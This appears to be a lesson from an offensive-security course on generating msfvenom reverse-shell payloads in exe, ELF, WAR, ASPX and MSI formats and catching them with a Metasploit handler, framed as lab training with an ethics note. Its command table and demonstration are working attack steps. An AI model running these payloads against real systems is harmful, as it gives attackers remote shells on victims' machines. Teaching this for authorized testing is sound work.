---
title: msfvenom Payload Generation
status: draft
level: intermediate
time: 60 min
created: 2026-12-20
prerequisites: [03-exploitation/02-metasploit-basics, 10-payloads/01-reverse-shell-reference]
tools: [msfvenom, msfconsole]
lab-safe: yes
---

# Lesson 10.02 — msfvenom Payload Generation

> After this lesson you can generate payloads in the right format and architecture for a target (exe, elf, dll, war, aspx, msi, raw shellcode) and catch them with a handler.

## 1. Concept

**msfvenom** builds standalone payloads you deliver however you like (upload, SMB, LOLBin) and catch with `multi/handler` (Lesson 03.02). It is the *payload generator* half of Metasploit, and — unlike exploit modules — it's **allowed everywhere on the OSCP exam**. The two decisions that matter: **payload** (what runs, and staged vs stageless) and **format** (how it's packaged for the target).

Analogy: msfvenom is a key-cutting machine. You pick the blank (format: exe/elf/war) and the cut (payload: reverse shell to your LHOST).

New terms (→ `GLOSSARY.md`): **staged vs stageless**, **format (-f)**, **architecture**, **bad characters**, **handler**.

## 2. Why it matters

- **Defender's view:** default msfvenom output is heavily signatured — recognizing the formats/payloads is basic detection, and it's why real operators don't ship raw msfvenom.
- **Attacker's view:** the fast way to a shell on an upload/RCE where you need a specific file type (`.aspx` for IIS, `.war` for Tomcat, `.msi` for AlwaysInstallElevated).

## 3. Essential commands

| Command | What it builds |
|---------|--------------|
| `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=.. LPORT=443 -f exe -o s.exe` | Windows meterpreter exe (staged) |
| `msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=443 -f exe -o s.exe` | Windows plain shell (stageless) |
| `msfvenom -p linux/x64/shell_reverse_tcp LHOST=.. LPORT=443 -f elf -o s` | Linux ELF |
| `msfvenom -p java/jsp_shell_reverse_tcp LHOST=.. LPORT=443 -f war -o s.war` | Tomcat WAR |
| `msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=443 -f aspx -o s.aspx` | IIS ASPX |
| `msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=443 -f msi -o s.msi` | MSI (AlwaysInstallElevated) |
| `msfvenom ... -f c` / `-f raw` | Raw shellcode for a loader (10.03) |
| `msfvenom -l payloads` / `-l formats` | List options |

Key flags: `-p` payload, `-f` format, `-o` output, `-a`/`--platform` arch/OS, `-b '\x00\x0a'` bad chars to avoid, `-e`/`-i` encoder/iterations.

## 4. Demonstration

**Build, host, catch** (ties 10.01 + 03.02 + 03.04):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.56.1 LPORT=443 -f exe -o rev.exe
python3 -m http.server 80        # host it
```

In msfconsole, start the matching handler:

```text
msf6 > use exploit/multi/handler
msf6 > set payload windows/x64/shell_reverse_tcp
msf6 > set LHOST 192.168.56.1
msf6 > set LPORT 443
msf6 > run
```

On the target, fetch and run `rev.exe` → handler catches the shell.

**Staged vs stageless:** `.../meterpreter/reverse_tcp` is *staged* (small stub pulls the rest over the network — the handler payload **must match exactly**). `.../shell_reverse_tcp` is *stageless* (self-contained, more reliable through odd network paths, slightly larger). When a staged payload "connects then dies," switch to stageless.

What to notice: the handler's `payload` must equal the one you generated. Match **architecture** (`x64` vs `x86`) to the target or the payload crashes. Pick the **format** to fit the delivery (WAR for Tomcat manager, ASPX for IIS upload, MSI for AlwaysInstallElevated).

## 5. Hands-on practice

Target: *your lab VMs.*

1. Generate a Windows stageless exe; host it; catch it with a matching handler.
2. Regenerate as *staged* meterpreter; note the handler payload must match.
3. Build a Linux ELF and catch it on a Linux VM.
4. Build one "delivery-specific" format (WAR or ASPX or MSI) relevant to a box you've seen.
5. Generate raw shellcode (`-f c`) to use in Lesson 10.03.

## 6. Verification

- [ ] I generated payloads in at least three formats.
- [ ] I matched a handler to staged vs stageless correctly.
- [ ] I caught shells on both Windows and Linux.
- [ ] I built a delivery-specific format.

## 7. Check yourself

1. Why is msfvenom allowed on the OSCP exam when exploit modules aren't?
2. What's the difference between staged and stageless, and when prefer stageless?
3. Why must handler payload and architecture match the generated payload?
4. Which format for Tomcat, for IIS, for AlwaysInstallElevated?

(Answers at the bottom.)

## 8. Ethics and safety note

Generated payloads are live malware. Build, host, and fire only within your lab/authorized scope, with LHOST set to your lab IP. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the msfvenom commands, formats, and handler settings per box to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add payloads 10.02 (msfvenom)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Connects then dies | Staged/handler mismatch | Match payload exactly, or use stageless |
| Payload crashes target | Wrong arch | Match `x86`/`x64` to the target |
| Caught by AV on write | Default signature | See evasion (09); recompile from raw shellcode |
| Handler no session | LHOST/LPORT wrong | Use lab IP; try 443; confirm target ran it |

## Further reading

- OffSec msfvenom cheat sheet; Metasploit Unleashed (payloads); `10-payloads/03-python-loaders.md`.

## Answers

1. msfvenom only generates payloads; the exam restricts automated *exploitation* (exploit modules/Meterpreter) to one box, not payload creation.
2. Staged sends a small stub that downloads the rest; stageless is self-contained. Prefer stageless for reliability through restrictive/odd network paths.
3. A staged handler must reassemble the exact payload, and wrong architecture code won't execute on the target CPU/OS.
4. Tomcat → WAR; IIS → ASPX; AlwaysInstallElevated → MSI.
